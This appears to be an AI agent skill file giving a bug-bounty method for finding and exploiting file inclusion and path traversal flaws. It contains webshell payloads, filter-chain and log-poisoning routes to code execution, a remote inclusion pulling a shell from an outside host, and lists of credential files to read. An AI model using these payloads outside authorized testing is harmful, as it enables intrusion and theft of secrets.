---
name: hunt-lfi
description: 'Hunts Local File Inclusion (LFI), Remote File Inclusion (RFI), and path
  traversal on web applications — any parameter that names a file, page, template, or
  path: page=/file=/template=/include=/download=/lang=. Covers directory traversal read
  (../../etc/passwd, ..%2f, double-encoding, ....// stripping bypass), PHP wrappers
  (php://filter base64 source disclosure, php://input, data://, expect://, zip://, phar://),
  the modern php://filter iconv filter-chain that upgrades a bare file-read to RCE with no
  upload and no writable file (Synacktiv), log poisoning → RCE, /proc/self/environ tricks,
  null-byte truncation (legacy), RFI via allow_url_include, and Apache CVE-2021-41773 /
  CVE-2021-42013 traversal. Includes blind/OOB confirmation and false-positive discipline.
  Use when testing a file/page/path parameter, hunting LFI/RFI/path traversal, reading
  /etc/passwd or .env, disclosing source, or escalating file-read to code execution.
  Activates for page=/file=/path=/template=/include= params, php://filter, filter-chain
  RCE, log poisoning, /proc/self/environ, web.config, and wp-config.php.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- LFI
- RFI
- path-traversal
- web-application
- php-wrappers
- filter-chain-rce
- log-poisoning
- source-disclosure
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1083
- OWASP-A01
- OWASP-A03
- CWE-22
- CWE-98
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1083
- T1505.003
owasp:
- A01:2021-Broken-Access-Control
- A03:2021-Injection
related_skills:
- hunt-rce
- hunt-ssrf
- source-leak-hunt
---
# Hunt: Local / Remote File Inclusion & Path Traversal

## When to Use

Use this skill when the target exposes any parameter that names a file, page, template,
module, or path — anything the backend turns into a filesystem read or an `include`/`require`
call. LFI lets you read files the application never meant to serve (`/etc/passwd`, `.env`,
`wp-config.php`, private keys) and, on PHP stacks, frequently upgrades to **remote code
execution** with no upload and no writable file.

Every `?page=`, `?file=`, `?template=`, `?download=`, language switcher, theme loader, and
PDF/report renderer is a candidate. Value scales sharply with what the read reaches:

- **PHP filter-chain → RCE** — the modern flagship. A bare `php://filter` *read* primitive
  becomes arbitrary PHP execution by chaining `iconv` conversions (Synacktiv, 2022). Highest
  impact, most-missed — try it on every php:// sink.
- File read exposing DB creds / API keys / cloud creds (`.env`, `wp-config.php`,
  `~/.aws/credentials`, `/proc/self/environ`) — backend takeover.
- Source disclosure via `php://filter/convert.base64-encode` — leaks code to find more sinks.
- RFI (`allow_url_include=On`) and log/session/phar poisoning — direct RCE when present.

**Authorization:** only test targets covered by an explicit, written engagement scope. File
reads can expose secrets and PII; confirm the host and application are in scope before
sending traversal or wrapper payloads, and avoid reading files outside what the engagement
permits.

## Prerequisites

- An out-of-band (OOB) listener you control: **Burp Collaborator**, `interactsh-client`, or a
  canarytoken (`https://canarytokens.org`). Mandatory for blind LFI and RFI confirmation.
- `ffuf` / `wfuzz` + SecLists (LFI wordlists) for parameter and path fuzzing; `gf` patterns.
- The Synacktiv `php_filter_chain_generator` for filter-chain RCE (no CVE; abuses `iconv`).
- The target's tech stack (PHP vs Java vs Node vs IIS) — it drives which sinks and files matter.

## The Confirmation Gate (read first — non-negotiable)

LFI is frequently **blind**: the file is parsed or executed but never reflected. Do **not**
claim LFI from indirect signals. This is the grounding discipline.

**NOT confirmation** (these fool people constantly):
- A different status code or error string for `../../etc/passwd` vs a normal value — the app
  may be string-matching `../` and returning a canned 403/500 without touching the filesystem.
- Your input **echoed in an error** (`failed to open '/var/www/../../etc/passwd'`) — that is
  the path *formatter*, not proof. A real read returns file **contents**, not your path.
- A page that merely "looks different" — reflected input or a WAF block page produces diffs
  unrelated to a real read.

**IS confirmation:**
- **Direct read:** actual file *contents* appear (a literal `root:x:0:0:root:/root:` line; valid
  PHP after base64-decoding a `php://filter` read).
- **Blind via OOB:** a `php://filter` chain or RFI payload that triggers a DNS/HTTP callback to
  your unique Collaborator subdomain (with the server's source IP) proves the include ran.
- **Blind via differential/timing:** a known-large file (`/etc/passwd`) vs a missing one
  (`/etc/passwd_nope_<rand>`) gives a stable, repeatable length/latency delta — triple-confirm
  with a second known-good path to rule out coincidence.

**Workflow:** sub-tag the OOB callback per sink (`lfi-page.<collab>`, `lfi-tpl.<collab>`) so a
hit tells you which parameter fired → send → wait 30–120s → poll → claim LFI **only** after a
content match, a confirmed callback, or a triple-confirmed delta. Echoed paths and lone
status-code changes are retracted.

## Workflow

### Step 1 — Identify candidate parameters and paths
High-signal parameters (URL and JSON body):
```
?page=  ?file=  ?path=  ?template=  ?view=  ?lang=  ?module=  ?include=  ?doc=
?load=  ?read=  ?content=  ?theme=  ?layout=  ?download=  ?img=  ?pdf=  ?report=  ?dir=
JSON: {"filename":...}  {"template":...}  {"path":...}
```
```bash
cat recon/$TARGET/urls.txt | gf lfi > recon/$TARGET/lfi-candidates.txt
ffuf -u "https://$TARGET/page.php?file=FUZZ" -w /usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \
  -mc all -fr "not found"
```

### Step 2 — Path traversal (read)
```bash
?file=../../../etc/passwd
?file=....//....//....//etc/passwd          # ../ stripped once → ....// survives
?file=..%2f..%2f..%2fetc%2fpasswd           # single URL-encode
?file=..%252f..%252f..%252fetc%252fpasswd   # double-encode (decoded twice server-side)
?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd        # encode the dots too
?file=/etc/passwd%00.png                    # null byte — PHP < 5.3.4 only
# Windows
?file=..\..\..\windows\win.ini
?file=..%5c..%5c..%5cwindows%5cwin.ini
?file=C:\inetpub\wwwroot\web.config
```
If the app prepends a fixed base dir, pad with extra `../`; if it appends `.php`, see the
bypass table (`?`/`#` truncation, null byte).

### Step 3 — PHP wrappers (source disclosure)
Always base64-encode source reads — raw `<?php ... ?>` is parsed and you see nothing:
```bash
?file=php://filter/convert.base64-encode/resource=index.php   # decode → source
?file=php://filter/convert.base64-encode/resource=../app/Config.php
?file=php://filter/read=string.rot13/resource=config.php
```

### Step 4 — PHP filter-chain → RCE (no upload, no writable file)
The modern flagship (Synacktiv, 2022). Chained `iconv` conversions inside `php://filter` emit
controlled bytes that prepend to the resource until a full `<?php ... ?>` payload is forged,
then `include()` runs it. No upload endpoint, no log access, no writable path required:
```bash
git clone https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
# prints a long  php://filter/convert.iconv.*|...|convert.base64-decode/resource=php://temp  string
?file=<long-filter-chain>&c=id
```
Gotchas: payloads run 10–50KB — if the param is length-capped or WAF-blocked, move it to a
POST body. For blind targets, set the chain payload to a Collaborator callback to confirm
execution OOB. Works even when log poisoning fails (`open_basedir`, unreadable logs).

### Step 5 — Code-execution wrappers (config prerequisites)
```bash
# data:// — executes inline; REQUIRES allow_url_include=On
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id   # <?php system($_GET['c']);?>
# php://input — body is the included resource; ALSO REQUIRES allow_url_include=On
#   POST ?file=php://input    body: <?php system($_GET['c']); ?>
# expect:// — direct exec; needs the (rare) expect extension loaded
?file=expect://id
```

### Step 6 — Remote File Inclusion (RFI)
Prerequisite `allow_url_include=On` (off by default on modern PHP, still seen on legacy hosts):
```bash
?file=http://OOB-HOST/shell.txt     # shell.txt = <?php system($_GET['c']); ?>
?file=http://OOB-HOST/shell.txt?    # trailing ? truncates an appended .php
# Detection without RCE: point at a Collaborator HTTP URL. A callback (server IP) = RFI
# confirmed even if execution is blocked. No callback = not RFI.
```

### Step 7 — Log poisoning → RCE
```bash
# 1) inject PHP into a log the include can read (verify it is readable first)
curl -s "https://$TARGET/" -H "User-Agent: <?php system(\$_GET['c']); ?>"
# 2) include it
?file=../../../var/log/apache2/access.log&c=id
?file=../../../var/log/nginx/access.log&c=id
?file=/proc/self/environ&c=id
```

### Step 8 — Session / phar / zip poisoning
```bash
?file=/var/lib/php/sessions/sess_<PHPSESSID>&c=id   # set payload in a stored field first
?file=phar:///var/www/uploads/evil.jpg              # PHAR + unserialize-on-metadata sink
?file=zip:///var/www/uploads/a.zip%23path/inside.txt
```

### Step 9 — Chain
Read source → find DB creds / new sinks → pivot. File read of `~/.aws/credentials` or
`/proc/self/environ` → cloud/IAM pivot. `php://filter` read → filter-chain RCE. Document each
hop with evidence before reporting.

## Payload / Bypass Reference

| Filter | Bypass |
|--------|--------|
| Strips `../` once | `....//` or `....\/` (re-forms `../` after the strip) |
| URL-decodes once | `%252f` (double-encode `/`), `%252e` for dots |
| Decodes once, blocks `..` | encode the dots: `%2e%2e%2f`, overlong `%c0%ae` (legacy) |
| Appends `.php` to input | `?` / `#` truncation; null byte `%00` (PHP < 5.3.4) |
| Blocks `php://` scheme | `PHP://`, `pHp://`, or fall back to `data://` / `expect://` |
| Prepends a fixed base dir | enough `../` to escape, or absolute path if no prefix is added |
| Blocks `/etc/passwd` literal | `/etc/./passwd`, `/etc//passwd`, path truncation |
| WAF on long filter-chains | move the chain to a POST body / minimize the payload |
| Windows | `..\..\..\windows\win.ini`, `..%5c..%5c` |

Sensitive files worth reading:
```
# Linux
/etc/passwd  /etc/hosts  /proc/self/environ  /proc/self/cmdline
/var/www/html/.env  /var/www/html/config.php  /var/www/html/wp-config.php
/home/*/.ssh/id_rsa  ~/.aws/credentials  /run/secrets/*  .git/config
# Windows / .NET
C:\Windows\win.ini  C:\inetpub\wwwroot\web.config  ..\..\web.config
C:\Windows\System32\inetsrv\config\applicationHost.config
```

Named CVEs / public techniques (grounding):
- **PHP filter-chain to RCE** — Synacktiv (2022); `php_filter_chain_generator`. Not a CVE —
  abuses documented `iconv` behaviour. Why a bare file-read becomes Critical.
- **CVE-2021-41773** — Apache 2.4.49 path traversal → file read, RCE with `mod_cgi`.
- **CVE-2021-42013** — Apache 2.4.50 incomplete-fix bypass (double-encoded `%%32%65`).
- **CVE-2024-4577** — PHP-CGI argument injection on Windows (Best-Fit encoding; XAMPP stacks).

## Validation Gate (before reporting)

Confirm all three — the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show real file *contents* (a literal `root:x:0:0:` line),
   a base64 read that decodes to valid source, or — for execution — `id`/`whoami` output you
   control or an OOB callback from inside the executed payload. "The payload was accepted" and
   an echoed path are not proof.
2. **What does the victim lose?** Non-sensitive read is Medium; a read exposing DB creds / API
   keys / private keys / cloud creds is High; RCE via filter-chain / RFI / log / phar / CVE is
   Critical. Name the crown jewels at risk, don't assert generic "LFI."
3. **Reproducible in 10 minutes from scratch?** Endpoint live, parameter present, payload fires
   reliably, and a second person can follow a Burp request + a payload file to the same result.

## Key Concepts

| Term | Definition |
|------|-----------|
| **LFI / RFI** | Inclusion of a local file vs a remote URL into the app's execution/read path |
| **php://filter** | PHP stream wrapper that transforms a read — base64 for source, iconv chains for RCE |
| **Filter-chain RCE** | Forging arbitrary PHP in-memory via chained `iconv` conversions (no upload needed) |
| **Log poisoning** | Writing PHP into a readable log (User-Agent/path), then including the log → RCE |
| **Blind LFI** | The file is read/executed but not reflected — confirmed via OOB callback or timing delta |
| **allow_url_include** | PHP ini flag (off by default) required for RFI, `data://`, and `php://input` exec |

## Tools & Systems

- **Burp Collaborator / interactsh** — OOB DNS+HTTP proof for blind LFI and RFI
- **php_filter_chain_generator (Synacktiv)** — turns a php:// read into RCE
- **ffuf / wfuzz + SecLists** — parameter and path fuzzing
- **dotdotpwn** — automated traversal fuzzing (`dotdotpwn -m http -h $TARGET -o unix`)
- **gf** — `gf lfi` to extract candidate parameters from a crawl

## Common Pitfalls

- **Calling an echoed path "LFI."** The classic false positive — error strings containing your
  path are formatting, not a read. Require file *contents* or an OOB callback.
- **Reading source without base64.** Raw `<?php ?>` is parsed and vanishes — always use
  `php://filter/convert.base64-encode` so even a truncated read decodes to recognizable bytes.
- **Skipping filter-chain RCE.** A "file read" on a php:// sink is almost always upgradeable to
  Critical — run the generator before settling for Medium.
- **Assuming `data://` / `php://input` / RFI work by default.** They need `allow_url_include=On`.
  Confirm, don't assume.
- **Poisoning a log you can't read.** Verify the log is readable (read it plain first) before
  injecting; `open_basedir` and log perms often block this — fall back to filter-chain.

## Related Skills & Chains

- **hunt-rce** — LFI is the most direct path to RCE on PHP/Java: filter-chain, log poisoning,
  phar:// deserialization. The php://filter iconv chain converts file-read → `?c=id` execution.
- **source-leak-hunt** — LFI reads of `.env`/`wp-config.php`/`config.yml` extract DB creds and
  API keys; source reads reveal the include base path and new sinks.
- **hunt-ssrf** — RFI and wrapper chains can reach internal hosts; an LFI primitive sometimes
  pivots into SSRF.
- Pairs with Hannibal's dork `params_lfi` category: dorks surface candidate `?file=`/`?page=`
  parameters; this skill confirms and exploits them.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
